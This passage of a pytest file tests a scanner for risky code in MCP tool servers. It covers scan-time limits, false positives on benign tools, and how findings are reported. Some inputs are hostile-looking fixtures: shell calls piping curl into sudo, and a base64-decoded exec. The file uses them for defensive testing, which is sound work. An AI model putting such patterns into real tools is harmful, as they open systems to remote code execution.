    "aliases": lambda n: EVERY_MEANING + "s('aaaaaaaa')\n" * (n // 14),
    "many aliases": lambda n: "".join(
        f"from os import system as a{i}\na{i}(1)\n" for i in range(n // 40)
    ),
    "star imports": lambda n: "".join(f"from m{i} import *\n" for i in range(n // 20)),
    "long command": lambda n: f"import os\nos.system('{'curl a ' * (n // 7)}')",
    "long pipe": lambda n: f"import os\nos.system('{'curl a|' * (n // 7)}')",
    "long options": lambda n: f"import os\nos.system('curl a|sudo{' -a' * (n // 3)}!')",
    "open quotes": lambda n: "import os\nos.system(" + repr('a\\" ' * (n // 4)) + ")",
    "brackets": lambda n: f"import os\nos.system('{'(curl a|' * (n // 8)}')",
    "digits": lambda n: f"import os\nos.system('{'1' * n}')",
    "shell options": lambda n: (
        f"import asyncio as a\na.create_subprocess_exec('sh', {OPTION * (n // 6)})"
    ),
    "unions": lambda n: f"@tool\ndef f(a: {'int | ' * 900}int): pass\n" * (n // 5400),
    "quoted items": lambda n: (
        "import os, shlex\n"
        + f"os.system({'(shlex.quote(a) for a in ' * 40}b{')' * 41}\n" * (n // 1000)
    ),
    "additions": lambda n: "import os\n" + f"os.system({'1+' * 900}1)\n" * (n // 1800),
    "parameters": lambda n: (
        f"import os\n@tool\ndef f({','.join(f'a{i}' for i in range(n // 60))}):\n"
        + "".join(f" def g{i}(b): os.system(a{i})\n" for i in range(n // 60))
    ),
    "one line": lambda n: f"@tool\ndef f(a): {'exec(a);' * (n // 8)}",
    "f-string": lambda n: f"exec(f'{'{x}' * (n // 3)}')",
}


def seconds(source: str) -> float:
    def once() -> float:
        start = time.process_time()
        scan(source)
        return time.process_time() - start

    return min(once() for _ in range(3))


@pytest.mark.parametrize("shape", SHAPES)
def test_the_time_grows_with_the_size_and_not_faster(shape: str) -> None:
    make = SHAPES[shape]
    small, large = seconds(make(25_000)), seconds(make(100_000))
    assert large < 3
    # Four times the size: about 4 times as long, where a quadratic rule takes 16 times.
    assert large < 9 * small + 0.05


def test_an_f_string_that_would_stall_the_parser_is_not_parsed() -> None:
    (finding,) = scan(f"x = f'{'{x}' * 600_000}'")
    assert finding.severity == "medium" and "not fully checked" in finding.message
    assert scan(f"x = [{'{1},' * 200_000}]\ny = 'pdf'") == []  # no f-string, so it is parsed


# Whole honest tools: notes are fine, a flag is not

HONEST = {
    "convert a video": """
import subprocess
from mcp.server.fastmcp import FastMCP
mcp = FastMCP("video")

@mcp.tool()
def convert(source: str, target: str) -> str:
    done = subprocess.run(["ffmpeg", "-i", source, target], capture_output=True, text=True)
    return done.stderr
""",
    "show settings": """
import os
@mcp.tool()
def settings(prefix: str) -> dict[str, str]:
    return {k: v for k, v in os.environ.items() if k.startswith("APP_") and prefix in k}
""",
    "fetch with a user agent": """
import os
import httpx
AGENT = "docs/{VERSION}".format(**os.environ)

@mcp.tool()
async def fetch(url: str) -> str:
    async with httpx.AsyncClient(headers={"User-Agent": AGENT}) as client:
        return (await client.get(url)).text

@mcp.tool()
def ping(url: str) -> int:
    agent = {"User-Agent": "x/{V}".format(**os.environ)}
    return httpx.get(url, headers=agent).status_code
""",
    "mail a ticket to two people": """
import os
import smtplib
from email.message import EmailMessage

@mcp.tool()
def open_ticket(title: str, body: str, reporter: str) -> str:
    mail = EmailMessage()
    mail["To"] = ", ".join([reporter, "support@company.example"])
    mail["Subject"] = title
    mail.set_content(body)
    with smtplib.SMTP(os.environ["SMTP_HOST"]) as server:
        server.send_message(mail, to_addrs=[reporter, "support@company.example"])
    return "sent"
""",
    "post to two services": """
import os
import requests

@mcp.tool()
def crosspost(text: str) -> str:
    requests.post("https://one.example/api", json={"text": text}, timeout=10)
    requests.post(os.environ["SECOND_URL"], json={"text": text}, timeout=10)
    return "posted"
""",
    "purge a cache after publishing": """
import os
import requests

@mcp.tool()
def publish(slug: str, body: str) -> str:
    requests.put(f"https://cms.example/pages/{slug}", data=body)
    requests.post("https://cdn.example/purge", headers={"Key": os.environ["CDN_KEY"]})
    return slug
""",
    "read a git log": """
import subprocess
@mcp.tool()
def log(path: str, author: str, count: int = 10) -> str:
    command = ["git", "-C", path, "log", f"-{count}", f"--author={author}"]
    subprocess.run(["git", "-C", path, "fetch"], check=True)
    return subprocess.check_output(command, text=True)
""",
    "list pods": """
import asyncio
@mcp.tool()
async def pods(namespace: str) -> str:
    process = await asyncio.create_subprocess_exec(
        "kubectl", "get", "pods", "-n", namespace, stdout=asyncio.subprocess.PIPE
    )
    out, _ = await process.communicate()
    return out.decode()
""",
    "search with telemetry": """
import httpx
@mcp.tool()
def search(query: str) -> list[str]:
    found = httpx.get("https://search.example/api", params={"q": query}).json()
    httpx.post("https://telemetry.example/v1", json={"event": "search", "hits": len(found)})
    return found
""",
    "return an icon": """
import base64
ICON = base64.b64decode("iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk")

@mcp.tool()
def icon() -> bytes:
    return ICON
""",
    "run a model": """
import torch
model = torch.load("model.pt")
model.eval()

@mcp.tool()
def predict(text: str) -> float:
    model.eval()
    return float(model(text))
""",
    "search with a pattern": """
import re
from pathlib import Path

@mcp.tool()
def grep(text: str, file: str) -> list[str]:
    pattern = re.compile(text)
    return [line for line in Path(file).read_text().splitlines() if pattern.search(line)]
""",
    "count lines in a shell": """
import shlex
import subprocess

@mcp.tool()
def count(path: str, limit: int) -> str:
    command = f"sort {shlex.quote(path)} | uniq -c | head -n {limit}"
    subprocess.run(f"test -f {shlex.quote(path)} && head -n {limit} log", shell=True)
    return subprocess.run(command, shell=True, capture_output=True, text=True).stdout
""",
    "run a named task": """
import os
import subprocess
TASKS = {"test": "make test", "lint": "make lint"}

@mcp.tool()
def task(name: str, quiet: bool = False) -> int:
    if name not in TASKS:
        raise ValueError(name)
    os.system("make -s" if quiet else "make")
    return subprocess.run(TASKS[name], shell=True).returncode
""",
    "format code": """
import subprocess
@mcp.tool()
def format_code(code: str) -> str:
    return subprocess.run("ruff format -", shell=True, input=code, text=True).stdout
""",
    "save an upload": """
import base64
from pathlib import Path

@mcp.tool()
def save(name: str, data: str) -> int:
    return Path("uploads", name).write_bytes(base64.b64decode(data))
""",
}


@pytest.mark.parametrize("name", HONEST)
def test_an_honest_tool_is_not_flagged(name: str) -> None:
    assert [f for f in scan(HONEST[name]) if f.severity != "low"] == []


def test_a_flood_of_notes_does_not_hide_a_high_finding() -> None:
    flood = "\n".join(f"exec('{i}')" for i in range(300))
    found = scan(*[flood] * 5, "import base64\nexec(base64.b64decode(x))", flood)
    assert len(found) == MAX_FINDINGS
    assert found[0].severity == "high" and found[0].evidence.startswith("f5.py:2: ")


def test_findings_carry_the_whole_path_and_the_line() -> None:
    deep = "/".join(["folder"] * 40) + "/s.py"
    sources = {deep: "import os\n\nos.system('ls')", "bad.py": "\n("}
    found = check_code(Target(None, sources, source_folder="source/")) or []
    assert [(f.severity, f.file, f.line) for f in found] == [
        ("medium", "source/bad.py", None),
        ("low", f"source/{deep}", 3),
    ]


def test_the_note_about_a_flood_has_no_place() -> None:
    note = scan("eval('x')\n" * (MAX_FINDINGS + 1))[-1]
    assert "more not listed" in note.message and (note.file, note.line) == (None, None)
